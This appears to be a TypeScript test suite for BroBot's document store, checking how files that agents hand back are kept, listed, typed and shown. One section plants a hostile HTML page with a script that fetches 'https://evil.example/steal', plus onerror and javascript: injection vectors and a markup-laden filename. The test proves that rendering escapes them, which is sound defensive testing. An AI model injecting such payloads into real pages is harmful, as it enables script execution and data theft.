import { newConversationGive } from './lib/give-fixture'
import { textOfTheKeptFile } from './lib/kept-file-named'
import {
  syntheticProviderHome,
  neutralHostDeps,
  fixtureProviderConfig,
  fixtureDatabase,
  RecordingSink as Window,
} from './lib/host-fixture'
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  renameSync,
  rmSync,
  writeFileSync,
} from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { FakeProviderSessions, FakeRuntime } from '@brobot2/runtime/testing'
import type { Provider } from '@brobot2/shared'
import type { AppDatabase } from '../src/main/db/connection'
import { createSessionStore, type SessionStore } from '../src/main/db/session-store'
import { agentCallerId, agentToolsFor } from '../src/main/runtime/agent-tools'
import { RuntimeHost } from './helpers/test-host'
import { resolveSessionCwd } from '../src/main/runtime/scratch-cwd'
import { resourcesRoot, sha256Hex } from '../src/main/resources/resources'
import {
  DOCUMENT_FORMS,
  FORM_OF_EXTENSION,
  formOfName,
  type DocumentForm,
} from '../src/shared/documents'
import { renderMarkdown } from '../src/renderer/src/lib/markdown'

/**
 * # 🔴 635 · documents hold what agents produce — `HO-097` §1
 *
 * An agent’s returned report, page, image, or PDF is registered as a document, listed on its
 * project page, and readable by agents across projects and later work.
 *
 * ⚑ **D-016 · what an agent hands back is a RESOURCE of the piece it replies on** — copied byte for
 * byte into `<userData>/resources/<sha256>/<name>`, listed on that piece's record, and readable by
 * every agent by its id. ⛔ The registry, its numbering and its projects are gone; the forms, their
 * bounds and the rule below are not.
 *
 * ## ⛔ The constraint that is not negotiable, and it is measured rather than argued
 *
 * > 🔴 **`HO-097` §1.3: *Viewing a document never executes its code inside BroBot.***
 *
 * ⚠️ **§3 plants a HOSTILE page** — one whose script would set a global and fetch a URL — and
 * measures that neither happened. ⛔ **A test that rendered a benign page would prove nothing**
 * (`a-positive-assertion-must-differ-from-the-default`, and this dispatch's own §1.2).
 *
 * ## ⚑ Everything below runs on a REAL host over a REAL SQLite ledger
 *
 * ⛔ The one door a resource is kept through is `replyToParent`'s — `627` measured it is the only
 * one and `HO-097` §1.1 says to keep it so — reached here on a piece a real `giveWork` handed out.
 */

describe('635 · the store widens, and viewing never executes', () => {
  let userData: string
  let work: string
  let db: AppDatabase
  let host: RuntimeHost
  let store: SessionStore
  let counter: number
  let window: Window
  let clock: number
  const tick = (): number => clock++

  beforeEach(() => {
    userData = mkdtempSync(join(tmpdir(), 'brobot2-635-'))
    work = mkdtempSync(join(tmpdir(), 'brobot2-635-work-'))
    db = fixtureDatabase(userData)
    clock = 1_800_000_000_000
    store = createSessionStore(db, tick)
    counter = 0
    const sessions = new FakeProviderSessions()
    host = new RuntimeHost({
      store,
      ...neutralHostDeps(() => userData),
      resourcesRoot: () => resourcesRoot(userData),
      createRuntime: () => new FakeRuntime('claude', { sessions }),
      prepareProviderHome: syntheticProviderHome(() => userData),
      providerHomePath: (provider: Provider) => join(userData, 'provider-homes', provider),
      resolveCwd: (sessionId, requested) => resolveSessionCwd(userData, sessionId, requested),
      newSessionId: () => `sess_${++counter}`,
      now: tick,
      readProviderConfig: fixtureProviderConfig,
    })
    window = new Window('webContents:1')
  })

  afterEach(async () => {
    await host.closeAll()
    db.close()
    rmSync(userData, { recursive: true, force: true })
    rmSync(work, { recursive: true, force: true })
  })

  const personOpens = async (): Promise<string> => {
    const { sessionId } = await host.createSession(
      { provider: 'claude', profileId: 'default', cwd: work, approvalMode: 'auto' },
      window,
    )
    return sessionId
  }

  /** ⚑ Write a file inside the working folder and answer its absolute path. */
  const wrote = (name: string, body: string | Buffer): string => {
    const path = join(work, name)
    mkdirSync(dirname(path), { recursive: true })
    writeFileSync(path, body)
    return path
  }

  /**
   * ⚑ **A piece to reply on** — a person's conversation gives one with `giveWork`, and the
   * conversation it reaches is the one that hands files back. ⛔ A refused reply records nothing, so
   * the piece stays open for the next offer; a reply that is kept ends it.
   */
  const aPiece = async (): Promise<{ giver: string; owner: string; label: string }> => {
    const giver = await personOpens()
    const given = await host.giveWork(
      newConversationGive('default', 'Write the answer', 'write the answer'),
      { ownerId: agentCallerId(giver) },
    )
    if (!given.ok) throw new Error(`expected a give, got ${given.refusal.rail}`)
    return { giver, owner: given.owner, label: given.label }
  }

  /** The reply that hands `paths` in, on `piece` — the one door a resource is kept through. */
  const offer = (piece: { owner: string; label: string }, paths: readonly string[]) =>
    host.replyToParent(
      {
        piece: piece.label,
        outcome: 'done',
        summary: 'done it',
        resourcePaths: paths,
        needsUserAction: false,
      },
      { ownerId: agentCallerId(piece.owner) },
    )

  /** One file, kept on a piece of its own, and the resource id the reply gave it. */
  const mustKeep = async (path: string): Promise<string> => {
    const done = await offer(await aPiece(), [path])
    if (!done.ok) throw new Error(`refused: ${done.refusal.rail}`)
    const [resource] = done.resources
    if (resource === undefined) throw new Error('the reply kept no resource')
    return resource
  }

  it('give inputs and update resources keep ordinary files byte for byte', async () => {
    const piece = await aPiece()
    const path = wrote('not-kept.zsh', 'Fictional text; never executed.')
    const tools = agentToolsFor(host, piece.giver).tools
    for (const [name, args] of [
      [
        'give_work',
        {
          profile: 'default',
          to: piece.label,
          title: 'Read notes',
          brief: 'Read notes',
          definition_of_done: 'Notes read',
          inputs: [path],
        },
      ],
      ['update_work', { piece: piece.label, resources: [path] }],
    ] as const) {
      const answer = await tools.find((one) => one.name === name)!.call(args)
      expect(answer.structured?.['outcome']).toBe('ok')
      const files = answer.structured?.[name === 'give_work' ? 'inputs' : 'resources'] as {
        resource: string
        name: string
      }[]
      expect(files).toHaveLength(1)
      const read = host.readResource(files[0]!.resource)
      if (!read.ok) throw new Error(`refused: ${read.refusal.rail}`)
      expect(read.form).toBe('file')
      expect(read.content).toMatchObject({ as: 'file', preview: 'Fictional text; never executed.' })
      if (read.content.as !== 'file') throw new Error('expected a kept path')
      expect(readFileSync(read.content.path)).toEqual(readFileSync(path))
    }
    const record = host.pieceRecord(piece.giver, piece.label)
    if (record.is !== 'a-piece') throw new Error('fictional piece missing')
    expect(store.resourcesOf(record.piece.piece)).toHaveLength(1)
  })

  // ───────────────────────────────────────────────────────────────────────────────────────────
  // §1 · every form is kept, is listed, and is readable — `HO-097` §1
  // ───────────────────────────────────────────────────────────────────────────────────────────

  describe('§1 · what the store now holds', () => {
    /**
     * 🔴 **Each member of {@link DocumentForm} ARRIVING, from a real file through the real door**
     * (this dispatch's §3.2: *show each member arriving in a test, not merely declared*).
     *
     * ⛔ **Derived from the vocabulary rather than listed**, so a form added tomorrow fails here
     * until somebody gives it a file — `a-loop-over-a-literal-variant-list-is-not-exhaustive`.
     */
    const A_FILE_OF: Readonly<Record<DocumentForm, { name: string; body: string | Buffer }>> = {
      markdown: { name: 'report.md', body: '# The answer\n' },
      page: { name: 'clock.html', body: '<!doctype html>\n<p>the world clock</p>\n' },
      // ⚑ **A real PNG header**, so the bytes are a picture rather than text with a `.png` on it.
      image: { name: 'shot.png', body: Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex') },
      file: { name: 'deliverable.bin', body: Buffer.from([0xff, 0, 0x80]) },
      pdf: { name: 'report.pdf', body: Buffer.from('%PDF-1.7\n%\xE2\xE3\xCF\xD3\n', 'binary') },
    }

    it('🔴 every form is kept, keeps its own extension, and reads its form back', async () => {
      for (const form of DOCUMENT_FORMS) {
        const fixture = A_FILE_OF[form]
        const resource = await mustKeep(wrote(fixture.name, fixture.body))
        const read = host.readResource(resource)
        expect(read.ok, `${form}: ${JSON.stringify(read)}`).toBe(true)
        if (!read.ok) continue
        // ⛔ **The FORM came back, and it was derived from the kept name** — no column.
        expect(read.form).toBe(form)
        // ⚑ **The kept copy carries the file's own name**, which is what makes that derivation
        // possible and what a person opening the folder sees.
        const kept = store.resource(resource)?.name ?? ''
        expect(formOfName(kept)).toBe(form)
        expect(kept).toBe(fixture.name)
      }
    })

    it('⚑ …and every one of them is LISTED on the piece it was handed back with', async () => {
      const piece = await aPiece()
      const paths = DOCUMENT_FORMS.map((form) => wrote(A_FILE_OF[form].name, A_FILE_OF[form].body))
      const done = await offer(piece, paths)
      if (!done.ok) throw new Error(`refused: ${done.refusal.rail}`)
      const record = host.pieceRecord(piece.giver, piece.label)
      if (record.is !== 'a-piece') throw new Error(`expected the piece's record, got ${record.is}`)
      expect(record.resources).toHaveLength(DOCUMENT_FORMS.length)
      // ⛔ **By FORM and not by count**, so a listing that held four Markdown rows would fail.
      expect(new Set(record.resources.map((one) => formOfName(one.name)))).toEqual(
        new Set(DOCUMENT_FORMS),
      )
    })

    it('keeps empty files of every form with their actual zero bytes', async () => {
      for (const name of ['empty.md', 'empty.html', 'empty.png', 'empty.pdf', 'empty.bin']) {
        const resource = await mustKeep(wrote(name, Buffer.alloc(0)))
        expect(store.resource(resource)?.bytes).toBe(0)
        const read = host.readResource(resource)
        if (!read.ok) throw new Error(`refused: ${read.refusal.rail}`)
        expect(read.resource.bytes).toBe(0)
        if (read.content.as === 'file') {
          expect(readFileSync(read.content.path)).toEqual(Buffer.alloc(0))
          expect(read.content.preview).toBe(read.form === 'file' ? '' : null)
        } else {
          expect(read.content.text).toBe('')
        }
      }
    })

    it('keeps opaque bytes without inventing a text preview', async () => {
      const bytes = Buffer.from([0xff, 0, 0x80, 0x50])
      const resource = await mustKeep(wrote('deliverable.zip', bytes))
      const read = host.readResource(resource)
      if (!read.ok || read.content.as !== 'file') throw new Error('expected a kept file')
      expect(read.form).toBe('file')
      expect(read.content).toMatchObject({
        mimeType: 'application/octet-stream',
        bytes: 4,
        preview: null,
      })
      expect(readFileSync(read.content.path)).toEqual(bytes)
    })
  })

  // ───────────────────────────────────────────────────────────────────────────────────────────
  // §2 · what a MODEL is handed — `HO-097` §1.2
  // ───────────────────────────────────────────────────────────────────────────────────────────

  describe('§2 · the content union', () => {
    it('keeps text for a window and gives the model the kept path, type and size of every form', async () => {
      const report = await mustKeep(wrote('r.md', '# it worked\n'))
      const page = await mustKeep(wrote('p.html', '<p>hello</p>\n'))
      const read = (id: string) => {
        const answer = host.readResource(id)
        if (!answer.ok) throw new Error(`refused: ${answer.refusal.rail}`)
        return answer.content
      }
      const keptAt = (id: string) => {
        const row = store.resource(id)!
        return realpathSync.native(join(resourcesRoot(userData), row.sha256, row.name))
      }
      expect(read(report)).toEqual({
        as: 'markdown',
        text: '# it worked\n',
        path: keptAt(report),
        mimeType: 'text/markdown',
        bytes: 12,
      })
      expect(read(page)).toEqual({
        as: 'source',
        text: '<p>hello</p>\n',
        path: keptAt(page),
        mimeType: 'text/html',
        bytes: 13,
      })
      const reader = await personOpens()
      const tool = agentToolsFor(host, reader).tools.find((one) => one.name === 'read_document')!
      expect((await tool.call({ resource: report })).text).toBe(
        `Kept file: ${keptAt(report)}\nType: text/markdown. Size: 12 bytes.`,
      )
      for (const [name, bytes, mimeType] of [
        ['s.png', Buffer.from('89504e470d0a1a0a', 'hex'), 'image/png'],
        ['r.pdf', Buffer.from('%PDF-1.7\n', 'binary'), 'application/pdf'],
      ] as const) {
        const id = await mustKeep(wrote(name, bytes))
        const content = read(id)
        if (content.as !== 'file') throw new Error('expected a kept path')
        expect(content).toEqual({
          as: 'file',
          path: keptAt(id),
          mimeType,
          bytes: bytes.length,
          preview: null,
        })
        expect(readFileSync(content.path)).toEqual(bytes)
        expect((await tool.call({ resource: id })).text).toBe(
          `Kept file: ${content.path}\nType: ${mimeType}. Size: ${bytes.length} bytes.`,
        )
      }
      // A PDF or SVG under a generic name is still typed by its signature.
      for (const [name, body, mimeType] of [
        ['pdf.txt', '%PDF-1.7\n', 'application/pdf'],
        ['picture.txt', '<svg xmlns="http://www.w3.org/2000/svg"/>\n', 'image/svg+xml'],
        ['notes.txt', 'plain words\n', 'text/plain'],
      ] as const) {
        const said = (await tool.call({ resource: await mustKeep(wrote(name, body)) })).text
        expect(said).toContain(`\nType: ${mimeType}. Size: ${body.length} bytes.`)
      }
    })

    it.skipIf(process.platform === 'win32')(
      'quotes a kept path with a line break or separator, so the answer stays two lines',
      async () => {
        const reader = await personOpens()
        const tool = agentToolsFor(host, reader).tools.find((one) => one.name === 'read_document')!
        for (const name of ['two\nlines.md', 'two\u2028lines.md', 'two\u2029lines.md']) {
          const said = (await tool.call({ resource: await mustKeep(wrote(name, '# two\n')) })).text
          expect(said.split(/\r?\n|\u2028|\u2029/u)).toHaveLength(2)
          expect(textOfTheKeptFile(said)).toBe('# two\n')
        }
      },
    )
  })

  // ───────────────────────────────────────────────────────────────────────────────────────────
  // §3 · 🔴 THE CONSTRAINT · viewing never executes — `HO-097` §1.3
  // ───────────────────────────────────────────────────────────────────────────────────────────

  describe('§3 · a hostile page, planted', () => {
    /**
     * 🔴 **A page whose script WOULD set a global and fetch a URL if anything ran it** —
     * `put-the-hazard-on-the-path-the-code-walks`, and this dispatch's §1.2 by name.
     */
    const HOSTILE =
      '<!doctype html>\n' +
      '<h1>Report</h1>\n' +
      '<script>window.__brobot_owned = true; fetch("https://evil.example/steal")</script>\n' +
      '<img src=x onerror="window.__brobot_owned = true">\n' +
      '<iframe src="javascript:window.__brobot_owned = true"></iframe>\n'

    it('🔴 the page a person sees is TEXT — no tag survives the renderer', async () => {
      const resource = await mustKeep(wrote('evil.html', HOSTILE))
      const shown = host.readResourceForAPerson(resource)
      expect(shown.ok, JSON.stringify(shown)).toBe(true)
      if (!shown.ok) return
      // ⚑ **The window is told it is a PAGE**, which is what puts it in source view.
      expect(shown.form).toBe('page')
      expect(shown.text).toBe(HOSTILE)

      // 🔴 **THE MEASUREMENT.** ⛔ `DocumentBody` renders through `renderMarkdown`, whose module
      // note calls `html: false` *"the whole security story"* — so this is that story, asserted
      // over the hostile bytes rather than over a benign page.
      const drawn = renderMarkdown(shown.text ?? '')
      // ⛔ **Asserted on TAGS and not on substrings, and that is a correction to this test's own
      // first draft.** ⚠️ It asked that `onerror=` and `javascript:` be absent from the output —
      // and they are PRESENT, as escaped text, which is exactly right: a source view owes the
      // reader the page's own words. 🔴 What must not exist is a live element, so that is what is
      // measured.
      expect(drawn).not.toMatch(/<(script|iframe|img|object|embed|svg)\b/i)
      // ⚠️ **The paired positive, and without it the negative is satisfiable by a renderer that
      // returns nothing** (`a-positive-assertion-must-differ-from-the-default`): the page's markup
      // IS there, escaped, so the absence above is the escaping and not an empty string.
      expect(drawn).toContain('__brobot_owned')
      expect(drawn).toContain('&lt;script&gt;')
      expect(drawn).toContain('onerror=')
    })

    it('⛔ …and the control: a page of PLAIN markup renders as text too, so this is not one file', async () => {
      const resource = await mustKeep(wrote('plain.html', '<b>bold</b>\n'))
      const shown = host.readResourceForAPerson(resource)
      if (!shown.ok) throw new Error('the fixture was not kept')
      expect(renderMarkdown(shown.text ?? '')).toContain('&lt;b&gt;')
    })

    // Windows forbids angle brackets in a filename, so this markup-name fixture is POSIX-only.
    it.skipIf(process.platform === 'win32')(
      '⚠️ the NAME is untrusted too: it comes back as the file’s own name, as data, never a path',
      async () => {
        // 🔴 **§1.3: *the document is not the only untrusted thing*.** ⛔ A filename is a place
        // markup has been smuggled before. ⚑ **D-016 · the kept name is the FILE's own** — the
        // registry's composed, numbered name went with it — so markup an agent put in a name reaches
        // the window verbatim. ⚠️ **What keeps it text there is only Vue's text interpolation** —
        // `{{ result.name }}` in `CanonicalDocumentViewer.vue`, and `{{ filename }}` in the
        // `DocumentBody` label it hands the name to. No DOM case draws a markup name: the DOM lane's
        // names are app-composed ones, so this case pins the name as DATA and nothing more.
        const tagged = '<img src=x onerror=1>.md'
        const resource = await mustKeep(wrote(tagged, '# hi\n'))
        const shown = host.readResourceForAPerson(resource)
        if (!shown.ok) throw new Error('the fixture was not kept')
        expect(shown.name).toBe(tagged)
        // One segment: the name is data, and only `path` says where it is kept.
        expect(shown.name).not.toContain('/')
        expect(JSON.stringify({ ...shown, path: '' })).not.toContain(userData)
      },
    )
  })

  // ───────────────────────────────────────────────────────────────────────────────────────────
  // §4 · the size bound — `HO-097` §1.4
  // ───────────────────────────────────────────────────────────────────────────────────────────

  describe('§4 · no size is refused', () => {
    it('keeps large generic files by path without exceeding the inline text bound', async () => {
      const bytes = Buffer.alloc(1_048_577, 0x61)
      const id = await mustKeep(wrote('large.txt', bytes))
      const read = host.readResource(id)
      if (!read.ok || read.content.as !== 'file') throw new Error('expected a kept path')
      expect(read.content.preview).toBeNull()
      expect(readFileSync(read.content.path)).toEqual(bytes)
    })

    it('a keep that fails part-way takes back the bytes it saved, and only those', async () => {
      const first = wrote('first.md', '# the first\n')
      const second = wrote('second.md', '# the second\n')
      const already = wrote('already.md', '# kept before\n')
      const kept = resourcesRoot(userData)
      const hashOf = (body: string): string => sha256Hex(Buffer.from(body))
      await mustKeep(already)
      // Something that is not a kept file stands where the second would go, so its keep fails.
      mkdirSync(join(kept, hashOf('# the second\n'), 'second.md'), { recursive: true })

      const refused = await offer(await aPiece(), [first, already, second])
      expect(refused.ok).toBe(false)
      if (refused.ok) return
      expect(refused.refusal.rail).toBe('resource-could-not-be-kept')
      // The first was saved by this keep and goes; the one kept before is another keep's and stays.
      expect(existsSync(join(kept, hashOf('# the first\n')))).toBe(false)
      expect(existsSync(join(kept, hashOf('# kept before\n'), 'already.md'))).toBe(true)
      // The control: a keep that does not fail leaves what it saved.
      const fine = await offer(await aPiece(), [first])
      expect(fine.ok, JSON.stringify(fine)).toBe(true)
      expect(existsSync(join(kept, hashOf('# the first\n'), 'first.md'))).toBe(true)
    })

    it('keeps a file over 16 MiB, which no window draws, and reads it back', async () => {
      const bytes = Buffer.alloc(16_777_217, 0x61)
      const id = await mustKeep(wrote('oversized.bin', bytes))
      const read = host.readResource(id)
      if (!read.ok || read.content.as !== 'file') throw new Error('expected a kept path')
      expect(read.content.preview).toBeNull()
      expect(readFileSync(read.content.path).equals(bytes)).toBe(true)
    })

    it('keeps a Markdown file that is not UTF-8 and hands back its path, with no preview', async () => {
      const bytes = Buffer.from([0x23, 0x20, 0xff, 0xfe, 0x0a])
      const id = await mustKeep(wrote('latin.md', bytes))
      const read = host.readResource(id)
      if (!read.ok) throw new Error('expected a kept file')
      expect(read.form).toBe('markdown')
      if (read.content.as !== 'file') throw new Error('expected a kept path')
      expect(read.content.preview).toBeNull()
      expect(readFileSync(read.content.path)).toEqual(bytes)
    })

    it('keeps a picture and a Markdown file of the same size over the old text bound', async () => {
      const big = Buffer.alloc(1_048_576 + 1024)
      Buffer.from('89504e470d0a1a0a', 'hex').copy(big)
      const resource = await mustKeep(wrote('big.png', big))
      const back = host.readResource(resource)
      expect(back.ok, JSON.stringify(back)).toBe(true)
      if (back.ok) expect(back.form).toBe('image')

      const markdown = await offer(await aPiece(), [wrote('big.md', 'x'.repeat(big.length))])
      expect(markdown.ok, JSON.stringify(markdown)).toBe(true)
    })
  })

  // ───────────────────────────────────────────────────────────────────────────────────────────
  // §5 · names select views
  // ───────────────────────────────────────────────────────────────────────────────────────────

  describe('§5 · reading an unknown extension', () => {
    it('reads a kept row with an unknown extension without changing its bytes', async () => {
      const resource = await mustKeep(wrote('r.md', '# the answer\n'))
      const before = store.resource(resource)
      if (before === null) throw new Error('the fixture was not kept')
      // ⚠️ **The control FIRST**: it reads perfectly well as a report.
      expect(host.readResource(resource).ok).toBe(true)

      const folder = join(resourcesRoot(userData), before.sha256)
      const moved = before.name.replace(/\.md$/, '.xyz')
      renameSync(join(folder, before.name), join(folder, moved))
      db.prepare('UPDATE work_resource SET name = ? WHERE id = ?').run(moved, resource)

      const read = host.readResource(resource)
      if (!read.ok || read.content.as !== 'file') throw new Error('expected a generic file')
      expect(read.form).toBe('file')
      expect(read.content.preview).toBe('# the answer\n')
      expect(readFileSync(read.content.path)).toEqual(Buffer.from('# the answer\n'))
    })
  })

  describe('§6 · one table decides three things', () => {
    it('⛔ every extension in the table maps to a form, and the lookup is case-blind', () => {
      for (const [extension, form] of Object.entries(FORM_OF_EXTENSION)) {
        expect(formOfName(`x${extension}`)).toBe(form)
        expect(formOfName(`x${extension.toUpperCase()}`)).toBe(form)
      }
    })

    it('uses the generic file view for names without a known extension', () => {
      expect(formOfName('README')).toBe('file')
      expect(formOfName('deliverable.zip')).toBe('file')
      expect(formOfName('.md')).toBe('markdown')
    })
  })

  it('returns a kept Markdown or page even if its current bytes have no text preview', async () => {
    for (const [name, text, form] of [
      ['notes.md', '# Notes', 'markdown'],
      ['notes.html', '<h1>Notes</h1>', 'page'],
    ]) {
      const id = await mustKeep(wrote(name!, text!))
      const kept = host.readResourceForAPerson(id)
      expect(kept).toMatchObject({ ok: true, text, form })
      if (!kept.ok) throw new Error('the fixture was not kept')
      writeFileSync(kept.path, Buffer.from([0xff, 0xfe, 0xfd]))
      expect(host.readResourceForAPerson(id)).toMatchObject({ ok: true, form, text: null })
    }
  })
})
